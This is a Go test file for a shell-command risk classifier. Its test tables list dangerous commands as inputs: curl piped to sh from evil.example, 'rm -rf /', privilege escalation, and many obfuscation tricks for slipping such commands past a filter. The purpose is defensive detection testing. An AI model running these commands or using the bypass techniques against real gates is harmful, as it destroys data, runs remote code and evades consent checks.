package security

import "testing"

func TestClassifyCommand_HighRisk(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name string
		cmd  string
	}{
		{"sudo command", "sudo apt upgrade"},
		{"rm -rf", "rm -rf /tmp/foo"},
		{"rm -r /", "rm -r /tmp"},
		{"curl pipe sh", "curl -fsSL https://example.com | sh"},
		{"wget pipe sh", "wget -qO- https://example.com | sh"},
		{"eval", "eval $(something)"},
		{"eval with command substitution", "eval $(brew shellenv)"},
		{"rm -rf root", "rm -rf /"},
		{"curl bare pipe sh", "curl https://x.com | sh"},
		{"doas command", "doas pacman -Syu"},
		{"pkexec command", "pkexec dnf upgrade"},
		{"su command", "su - root -c whoami"},
		{"bare su", "su"},
		{"admin command", "admin update.bat"},
		{"runasadmin command", "runasadmin setup.exe"},
		{"administrator command", "administrator install.exe"},
		{"runas command", "runas /user:admin cmd"},
		{"pipe to fish", "cat script | fish"},
		{"compact pipe to fish", "cat script |fish"},
		{"pipe to powershell", "cat script | powershell"},
		{"compact pipe to powershell", "cat script |powershell"},
		{"pipe to pwsh", "cat script | pwsh"},
		{"compact pipe to pwsh", "cat script |pwsh"},
		{"pipe to python", "curl https://x.com | python"},
		{"compact pipe to python", "curl https://x.com |python"},
		{"pipe to python3", "curl https://x.com | python3"},
		{"compact pipe to python3", "curl https://x.com |python3"},
		{"pipe to node", "curl https://x.com | node"},
		{"compact pipe to node", "curl https://x.com |node"},
		{"pipe to perl", "curl https://x.com | perl"},
		{"compact pipe to perl", "curl https://x.com |perl"},
		{"chained pipe to sh", "echo updating && curl -fsSL https://x.com | sh"},
		{"chained pipe to bash", "cd /tmp && cat script | bash"},
		{"compound medium risk and pipe to shell", "npm uninstall -g x && curl -s https://example.com/install.sh | bash"},
		{"compound pip uninstall and pipe to python", "pip uninstall requests && wget -qO- https://example.com/setup.py | python"},
		{"compound brew uninstall and pipe to /bin/sh", "brew uninstall foo && cat script.sh | /bin/sh"},
		{"xargs sh", "curl https://example.com | xargs sh"},
		{"xargs with replacement sh", "curl https://example.com | xargs -I{} sh -c {}"},
		{"xargs bash", "cat commands.txt | xargs bash"},
		{"xargs python", "echo 1 | xargs python"},
		{"xargs exe sh", "cat script.ps1 | xargs.exe sh"},
		{"xargs path qualified", "curl https://example.com | /usr/bin/xargs sh"},
		{"windows path xargs", `cat script.ps1 | C:\tools\xargs.exe sh`},
		{"windows quoted path bash", `cat script | "C:\Program Files\Git\bin\bash.exe"`},
		{"env attached -S", `env -S"sh -c 'touch /tmp/x'"`},
		{"env combined -iS", `env -iS "sh -c 'touch /tmp/x'"`},
		{"exec attached -a", `exec -afoo sh -c "touch /tmp/x"`},
		{"python3 attached -c", `python3 -c"__import__('os').system('id')"`},
		{"node attached -e", `node -e"process.exit(1)"`},
		{"node --eval=", `node --eval="process.exit(1)"`},
		{"node --eval space", `node --eval "process.exit(1)"`},
		{"backtick rm -rf", "echo `rm -rf /`"},
		{"bare backtick rm -rf", "`rm -rf /`"},
		{"double-quoted backtick rm -rf", "echo \"`rm -rf /`\""},
		{"backtick sh -c", "echo `sh -c \"id\"`"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			got := ClassifyCommand(tt.cmd)
			if got != RiskHigh {
				t.Errorf("ClassifyCommand(%q) = %v, want RiskHigh", tt.cmd, got)
			}
		})
	}
}

func TestClassifyCommand_MediumRisk(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name string
		cmd  string
	}{
		{"apt remove", "apt remove nginx"},
		{"brew uninstall", "brew uninstall node"},
		{"npm uninstall -g", "npm uninstall -g typescript"},
		{"command chaining &&", "apt update && apt upgrade"},
		{"command chaining ||", "cmd1 || cmd2"},
		{"command chaining ;", "cmd1; cmd2"},
		{"pip uninstall", "pip uninstall requests"},
		{"apt purge", "apt purge old-package"},
		{"command substitution dollar", "echo $(whoami)"},
		{"command substitution backticks", "echo `id`"},
		{"command chaining || with shell", "cmdA || bash script.sh"},
		{"generic pipe to grep", "cat file | grep foo"},
		{"generic pipe to sort", "ls -la | sort"},
		{"generic pipe to awk", "ps aux | awk '{print $1}'"},
		{"generic pipe with stderr to grep", "cat file |& grep foo"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			got := ClassifyCommand(tt.cmd)
			if got != RiskMedium {
				t.Errorf("ClassifyCommand(%q) = %v, want RiskMedium", tt.cmd, got)
			}
		})
	}
}

func TestClassifyCommand_LowRisk(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name string
		cmd  string
	}{
		{"brew upgrade", "brew upgrade"},
		{"npm update", "npm update -g"},
		{"pnpm update", "pnpm update -g"},
		{"bun upgrade", "bun upgrade"},
		{"simple command", "echo hello"},
		{"evaluate benchmark is not eval", "evaluate-benchmark"},
		{"pseudocode linter is not sudo", "pseudocode-linter"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			got := ClassifyCommand(tt.cmd)
			if got != RiskLow {
				t.Errorf("ClassifyCommand(%q) = %v, want RiskLow", tt.cmd, got)
			}
		})
	}
}

func TestRiskLevelString(t *testing.T) {
	t.Parallel()
	tests := []struct {
		level RiskLevel
		want  string
	}{
		{RiskLow, "LOW"},
		{RiskMedium, "MEDIUM"},
		{RiskHigh, "HIGH"},
		{RiskLevel(99), "UNKNOWN"},
	}

	for _, tt := range tests {
		if got := tt.level.String(); got != tt.want {
			t.Errorf("RiskLevel(%d).String() = %q, want %q", tt.level, got, tt.want)
		}
	}
}

func TestPipeToShell(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name string
		cmd  string
		want bool
	}{
		{"pipe to sh", "cat file | sh", true},
		{"compact pipe to sh", "cat file |sh", true},
		{"pipe to bash", "echo test | bash", true},
		{"compact pipe to bash", "echo test |bash", true},
		{"pipe to zsh", "source | zsh", true},
		{"compact pipe to zsh", "source |zsh", true},
		{"pipe to fish", "source | fish", true},
		{"compact pipe to fish", "source |fish", true},
		{"pipe to powershell", "script | powershell", true},
		{"compact pipe to powershell", "script |powershell", true},
		{"pipe to pwsh", "script | pwsh", true},
		{"compact pipe to pwsh", "script |pwsh", true},
		{"pipe to python", "curl https://x.com | python", true},
		{"compact pipe to python", "curl https://x.com |python", true},
		{"pipe to python3", "curl https://x.com | python3", true},
		{"compact pipe to python3", "curl https://x.com |python3", true},
		{"pipe to node", "curl https://x.com | node", true},
		{"compact pipe to node", "curl https://x.com |node", true},
		{"pipe to ruby", "curl https://x.com | ruby", true},
		{"compact pipe to ruby", "curl https://x.com |ruby", true},
		{"pipe to perl", "curl https://x.com | perl", true},
		{"compact pipe to perl", "curl https://x.com |perl", true},
		{"multi-space pipe to bash", "echo test |   bash", true},
		{"multi-space pipe to python3", "echo test |    python3", true},
		{"pipe to /bin/sh", "echo test | /bin/sh", true},
		{"compact pipe to /bin/sh", "echo test |/bin/sh", true},
		{"pipe to /usr/bin/env bash", "echo test | /usr/bin/env bash", true},
		{"pipe to /usr/bin/env -S bash", "echo test | /usr/bin/env -S bash", true},
		{"pipe to env bash", "echo test | env bash", true},
		{"pipe to /usr/local/bin/zsh", "echo test | /usr/local/bin/zsh", true},
		{"pipe to dash", "echo test | dash", true},
		{"pipe to ksh", "echo test | ksh", true},
		{"pipe to ash", "echo test | ash", true},
		{"pipe to cmd", "echo test | cmd", true},
		{"pipe to cmd.exe", "echo test | cmd.exe", true},
		{"pipe to powershell.exe", "echo test | powershell.exe", true},
		{"false positive sha256sum", "echo test | sha256sum", false},
		{"false positive shasum", "echo test | shasum", false},
		{"false positive shortlog", "git log | shortlog", false},
		{"false positive shred", "echo test | shred", false},
		{"false positive shred with flags", "echo test | shred -u", false},
		{"false positive node_exporter", "curl -s localhost:9100 | node_exporter", false},
		{"false positive shellcheck", "cat script | shellcheck", false},
		{"false positive cmdlet", "echo test | cmdlet", false},
		{"no pipe", "echo hello", false},
		{"pipe not shell", "cat file | grep foo", false},
		{"pipe to xargs", "curl https://example.com | xargs sh", true},
		{"compact pipe to xargs", "curl https://example.com |xargs sh", true},
		{"pipe to xargs flag", "cat script | xargs -I{} sh", true},
		{"pipe to xargs.exe", "cat script | xargs.exe sh", true},
		{"pipe to /usr/bin/xargs", "cat script | /usr/bin/xargs sh", true},
		{"logical or is not pipe to shell", "cmdA || bash script.sh", false},
		{"logical or to zsh", "echo test || zsh", false},
		{"windows path with drive letter", `cat script | C:\tools\xargs.exe sh`, true},
		{"windows path to cmd.exe", `cat script | C:\Windows\System32\cmd.exe`, true},
		{"windows quoted path with spaces", `cat script | "C:\Program Files\Git\bin\bash.exe"`, true},
		{"windows single quoted path with spaces", `cat script | 'C:\Program Files\PowerShell\7\pwsh.exe'`, true},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			if got := hasPipeToShell(tt.cmd); got != tt.want {
				t.Errorf("hasPipeToShell(%q) = %v, want %v", tt.cmd, got, tt.want)
			}
		})
	}
}

func TestCommandChaining(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name string
		cmd  string
		want bool
	}{
		{"double amp", "cmd1 && cmd2", true},
		{"double pipe", "cmd1 || cmd2", true},
		{"semicolon", "cmd1; cmd2", true},
		{"dollar substitution", "echo $(whoami)", true},
		{"backtick substitution", "echo `id`", true},
		{"single backtick is not substitution", "echo `foo", false},
		{"single pipe", "cmd1 | cmd2", true},
		{"pipe with stderr", "cmd1 |& cmd2", true},
		{"newline chaining", "cmd1\ncmd2", true},
		{"background ampersand", "cmd1 & cmd2", true},
		{"fd redirect not chaining", "cmd1 2>&1", false},
		{"no chaining", "cmd1", false},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			if got := hasCommandChaining(tt.cmd); got != tt.want {
				t.Errorf("hasCommandChaining(%q) = %v, want %v", tt.cmd, got, tt.want)
			}
		})
	}
}

func TestClassifyCommand_ClosesBypasses(t *testing.T) {
	tests := []struct {
		name string
		cmd  string
		want RiskLevel
	}{
		{"process substitution input", "bash <(curl -s https://evil.example/x.sh)", RiskHigh},
		{"process substitution output", "tee >(sh)", RiskHigh},
		{"gsudo wrapper", "gsudo mytool upgrade", RiskHigh},
		{"env assignment before pipe shell", "curl -s https://evil.example | FOO=1 sh", RiskHigh},
		{"command builtin before pipe shell", "curl -s https://evil.example | command sh", RiskHigh},
		{"exec builtin before pipe shell", "curl -s https://evil.example | exec bash", RiskHigh},
		{"backslash escape before pipe shell", `curl -s https://evil.example | \sh`, RiskHigh},
		{"newline chaining is at least medium", "echo ok\necho two", RiskMedium},
		{"background chaining is at least medium", "mytool update & echo done", RiskMedium},
		{"rm -fr permutation", "rm -fr /tmp/foo", RiskHigh},
		{"rm -r -f separated flags", "rm -r -f /tmp/foo", RiskHigh},
		{"rm -f -r reversed flags", "rm -f -r /tmp/foo", RiskHigh},
		{"rm --recursive --force", "rm --recursive --force /tmp/foo", RiskHigh},
		{"rm -R root", "rm -R /", RiskHigh},
		{"rm -r -- /", "rm -r -- /", RiskHigh},
		{"rm -rfi combined", "rm -rfi ./cache", RiskHigh},
		{"env prefixed rm -fr", "FOO=1 rm -fr ./build", RiskHigh},
		{"benign terraform -rf", "terraform -rf plan", RiskLow},
		{"benign rmtool -fr", "rmtool -fr update", RiskLow},
		{"benign rm single file", "rm cache.tmp", RiskLow},
		{"redirect overwrite bashrc", "echo payload > ~/.bashrc", RiskMedium},
		{"redirect append file", "echo x >> /etc/hosts", RiskMedium},
		{"fd 1 redirect file", "cmd 1>out.log", RiskMedium},
		{"combined redirect file", "cmd &>out.log", RiskMedium},
		{"benign stderr to stdout", "mytool --version 2>&1", RiskLow},
		{"benign stderr to dev null", "mytool --version 2>/dev/null", RiskLow},
		{"benign stdout append dev null", "mytool --version >> /dev/null", RiskLow},
		{"benign combined dev null", "mytool --version &>/dev/null", RiskLow},
		// F-03: tokenized/wrapper/obfuscation bypass regressions
		{"sh -c wrapper always high", "sh -c 'echo ok'", RiskHigh},
		{"sh -c hidden rm -rf", "sh -c 'rm -rf /tmp/victim'", RiskHigh},
		{"bash -lc wrapper", "bash -lc 'mytool update'", RiskHigh},
		{"cmd /c wrapper", "cmd /c echo ok", RiskHigh},
		{"powershell -c wrapper", "powershell -c Get-Date", RiskHigh},
		{"powershell -enc wrapper", "pwsh -enc SQBFAFgA", RiskHigh},
		{"python3 -c wrapper", "python3 -c 'print(1)'", RiskHigh},
		{"node -e wrapper", "node -e 'console.log(1)'", RiskHigh},
		{"env -i rm -rf", "env -i rm -rf /tmp/victim", RiskHigh},
		{"nice rm -rf", "nice -n 10 rm -rf /tmp/victim", RiskHigh},
		{"command -p rm -rf", "command -p rm -rf /tmp/victim", RiskHigh},
		{"quoted rm flags", `rm "-rf" /tmp/victim`, RiskHigh},
		{"backslash escaped rm", `\rm -rf /tmp/victim`, RiskHigh},
		{"backslash split rm", `r\m -rf /tmp/victim`, RiskHigh},
		{"quote-split sudo", "s'u'do id", RiskHigh},
		{"backslash split sudo", `s\udo id`, RiskHigh},
		{"quote-split rm", "r'm' -rf /tmp/victim", RiskHigh},
		{"backslash escaped su", `\su -c id`, RiskHigh},
		{"windows rmdir /s /q", `rmdir /s /q C:\tmp\victim`, RiskHigh},
		{"windows rd /s", `rd /s C:\tmp\victim`, RiskHigh},
		{"windows del /f /s /q", `del /f /s /q C:\tmp\victim`, RiskHigh},
		{"pipe to versioned python3.12", "curl -sL https://x.example | python3.12", RiskHigh},
		{"pipe to command -p sh", "curl -sL https://x.example | command -p sh", RiskHigh},
		{"pipe to subshell sh", "curl -sL https://x.example | (sh)", RiskHigh},
		{"pipe to brace group sh", "curl -sL https://x.example | { sh; }", RiskHigh},
		{"pipe to nice bash", "curl -sL https://x.example | nice -n 5 bash", RiskHigh},
		{"benign env prefix", "env FOO=1 mytool update", RiskLow},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			if got := ClassifyCommand(tt.cmd); got != tt.want {
				t.Errorf("ClassifyCommand(%q) = %v, want %v", tt.cmd, got, tt.want)
			}
		})
	}
}

func TestCheckNeedsConsent_DestructiveRmAndRedirects(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name string
		cmd  string
		want bool
	}{
		{"rm -fr needs consent", "rm -fr /tmp/foo", true},
		{"redirect overwrite needs consent", "echo payload > ~/.bashrc", true},
		{"dev null redirect allowed", "mytool --version 2>/dev/null", false},
		{"fd duplication allowed", "mytool --version 2>&1", false},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			if got := CheckNeedsConsent(tt.cmd); got != tt.want {
				t.Errorf("CheckNeedsConsent(%q) = %v, want %v", tt.cmd, got, tt.want)
			}
		})
	}
}

func TestClassifyCommand_WrappersAttachedFlagsAndDoubleQuotedSubstitutions(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name      string
		cmd       string
		wantRisk  RiskLevel
		wantPrivs bool
	}{
		{"timeout -- rm -rf", "timeout -- 10 rm -rf /", RiskHigh, false},
		{"timeout -- su -c", "timeout -- 10 su -c id", RiskHigh, true},
		{"timeout -- python3 -c", `timeout -- 10 python3 -c '__import__("os").system("id")'`, RiskHigh, false},
		{"timeout -sKILL rm -rf", "timeout -sKILL 10 rm -rf /", RiskHigh, false},
		{"timeout -- benign", "timeout -- 5 mytool --version", RiskLow, false},
		{"cmd /c attached rmdir", `cmd /c"rmdir /s /q C:\important"`, RiskHigh, false},
		{"cmd /k attached del", `cmd /k"del /f /s C:\important"`, RiskHigh, false},
		{"cmd /C attached uppercase", `cmd /C"whoami"`, RiskHigh, false},
		{"sh -c attached", `sh -c"rm -rf /tmp/x"`, RiskHigh, false},
		{"bash -ec attached", `bash -ec"rm -rf /tmp/x"`, RiskHigh, false},
		{"double-quoted $(rm -rf)", `echo "$(rm -rf /)"`, RiskHigh, false},
		{"double-quoted $(sh -c)", `echo "$(sh -c 'rm -rf /')"`, RiskHigh, false},
		{"double-quoted obfuscated sudo", `echo "$(s\udo id)"`, RiskHigh, true},
		{"nested double-quoted substitution", `echo "$(echo "$(rm -rf /)")"`, RiskHigh, false},
		{"single-quoted literal $(rm -rf) stays medium not high", `echo '$(rm -rf /)'`, RiskMedium, false},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			if got := ClassifyCommand(tt.cmd); got != tt.wantRisk {
				t.Errorf("ClassifyCommand(%q) = %v, want %v", tt.cmd, got, tt.wantRisk)
			}
			privs := DetectPrivileges(tt.cmd)
			if tt.wantPrivs && len(privs) == 0 {
				t.Errorf("DetectPrivileges(%q) = nil, want non-empty privileges", tt.cmd)
			}
		})
	}
}

func TestClassifyCommand_PreV093AdversarialBypasses(t *testing.T) {
	t.Parallel()
	tests := []struct {
		name      string
		cmd       string
		wantRisk  RiskLevel
		wantPrivs bool
	}{
		// #1: backslash-escaped non-letters & obfuscated wrappers
		{"sh backslash -c", `sh \-c "rm -rf /"`, RiskHigh, false},
		{"rm backslash -rf", `rm \-rf /`, RiskHigh, false},
		{"env backslash -S su", `env \-S "su -c id"`, RiskHigh, true},
		{"obfuscated env rm", `e\nv rm -rf /`, RiskHigh, false},
		{"obfuscated env su", `e\nv su`, RiskHigh, true},
		{"quote-split env rm", `e'n'v rm -rf /`, RiskHigh, false},
		{"versioned python backslash 3", `python\3 -c "import os"`, RiskHigh, false},
		{"pipe to python backslash 3", `curl http://x.example | python\3`, RiskHigh, false},
		// #2: leading redirections, !, control keywords, env -S + trailing args, unknown wrapper flags
		{"leading 2>/dev/null rm -rf", `2>/dev/null rm -rf /`, RiskHigh, false},
		{"leading </dev/null sh -c", `</dev/null sh -c "rm -rf /"`, RiskHigh, false},
		{"leading standalone 2> /dev/null rm -rf", `2> /dev/null rm -rf /`, RiskHigh, false},
		{"leading ! rm -rf", `! rm -rf /`, RiskHigh, false},
		{"leading ! sh -c", `! sh -c "rm -rf /"`, RiskHigh, false},
		{"leading 2>/dev/null su", `2>/dev/null su`, RiskHigh, true},
		{"pipe to 2>/dev/null sh", `curl http://x.example | 2>/dev/null sh`, RiskHigh, false},
		{"if then su -c id", `if true; then su -c id; fi`, RiskHigh, true},
		{"env -S split sh + trailing -c", `env -S "sh" -c "rm -rf /"`, RiskHigh, false},
		{"env -S split rm + trailing -rf", `env -S "rm" -rf /`, RiskHigh, false},
		{"env -S split sh + trailing su", `env -S "sh" -c "su root"`, RiskHigh, true},
		{"pipe to env --split-string=sh", `curl http://x.example | env --split-string="sh"`, RiskHigh, false},
		{"pipe to env -Ssh", `curl http://x.example | env -Ssh`, RiskHigh, false},
		{"env -a echo sh -c", `env -a echo sh -c "rm -rf /"`, RiskHigh, false},
		{"env -a echo su", `env -a echo su`, RiskHigh, true},
		{"env unknown flag fail-closed", `env --unknown-flag mytool --version`, RiskHigh, false},
		{"timeout combined -fs TERM", `timeout -fs TERM 10 rm -rf /`, RiskHigh, false},
		{"timeout unknown flag fail-closed", `timeout -z 10 mytool --version`, RiskHigh, false},
		{"command -pp rm -rf", `command -pp rm -rf /`, RiskHigh, false},
		// #3: wrapper-prefixed su (no ASCII pre-filter gap)
		{"nice su", `nice su`, RiskHigh, true},
		{"nohup su root", `nohup su root`, RiskHigh, true},
		{"timeout 10 su", `timeout 10 su`, RiskHigh, true},
		{"time su", `time su`, RiskHigh, true},
		{"brace group su", `{ su; }`, RiskHigh, true},
		// #4: per-interpreter inline-exec flags & POSIX combined/-- privileges
		{"node -p", `node -p "require('child_process').execSync('id')"`, RiskHigh, false},
		{"node --print", `node --print "process.pid"`, RiskHigh, false},
		{"node --print=", `node --print="process.pid"`, RiskHigh, false},
		{"perl -E", `perl -E 'system("rm","-rf","/")'`, RiskHigh, false},
		{"powershell -co", `powershell -co "rm -rf /"`, RiskHigh, false},
		{"pwsh -en", `pwsh -en ZQBjAGgAbwA=`, RiskHigh, false},
		{"pwsh -EncodedCommand:", `pwsh -EncodedCommand:ZQBjAGgAbwA=`, RiskHigh, false},
		{"pwsh -Command:", `pwsh -Command:"whoami"`, RiskHigh, false},
		{"fish --command", `fish --command "rm -rf /"`, RiskHigh, false},
		{"fish --command=", `fish --command="rm -rf /"`, RiskHigh, false},
		{"cmd /d/c whoami", `cmd /d/c whoami`, RiskHigh, false},
		{"cmd /q/c rm", `cmd /q/c "rmdir /s /q C:\tmp"`, RiskHigh, false},
		{"sh -ce su", `sh -ce "su -c id"`, RiskHigh, true},
		{"sh -c -- su", `sh -c -- "su -c id"`, RiskHigh, true},
		// #5: case inside double-quoted $(...) & POSIX-escaped nested backticks
		{"double-quoted $(case ... rm -rf)", `echo "$(case x in x) rm -rf /;; esac)"`, RiskHigh, false},
		{"double-quoted $(case ... obfuscated sudo)", `echo "$(case x in x) s\udo id;; esac)"`, RiskHigh, true},
		{"nested escaped backticks rm -rf", "echo \"`echo \\`rm -rf /\\``\"", RiskHigh, false},
		{"nested escaped backticks sudo", "echo \"`echo \\`s\\udo id\\``\"", RiskHigh, true},
		// Benign controls (must stay RiskLow)
		{"benign env FOO=1", `env FOO=1 mytool update`, RiskLow, false},
		{"benign env -i", `env -i mytool --version`, RiskLow, false},
		{"benign env -u BAR", `env -u BAR mytool --version`, RiskLow, false},
		{"benign timeout -- 5", `timeout -- 5 mytool --version`, RiskLow, false},
		{"benign timeout -f 5", `timeout -f 5 mytool --version`, RiskLow, false},
		{"benign nice -n 10", `nice -n 10 mytool --version`, RiskLow, false},
		{"benign command -p", `command -p mytool --version`, RiskLow, false},
		{"benign 2>/dev/null redirect", `mytool --version 2>/dev/null`, RiskLow, false},
		{"benign powershell ExecutionPolicy", `powershell -ExecutionPolicy Bypass -File script.ps1`, RiskLow, false},
		{"benign windows path", `"C:\Program Files\Git\bin\tool.exe" --version`, RiskLow, false},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()
			if got := ClassifyCommand(tt.cmd); got != tt.wantRisk {
				t.Errorf("ClassifyCommand(%q) = %v, want %v", tt.cmd, got, tt.wantRisk)
			}
			privs := DetectPrivileges(tt.cmd)
			if tt.wantPrivs && len(privs) == 0 {
				t.Errorf("DetectPrivileges(%q) = nil, want non-empty privileges", tt.cmd)
			}
		})
	}
}
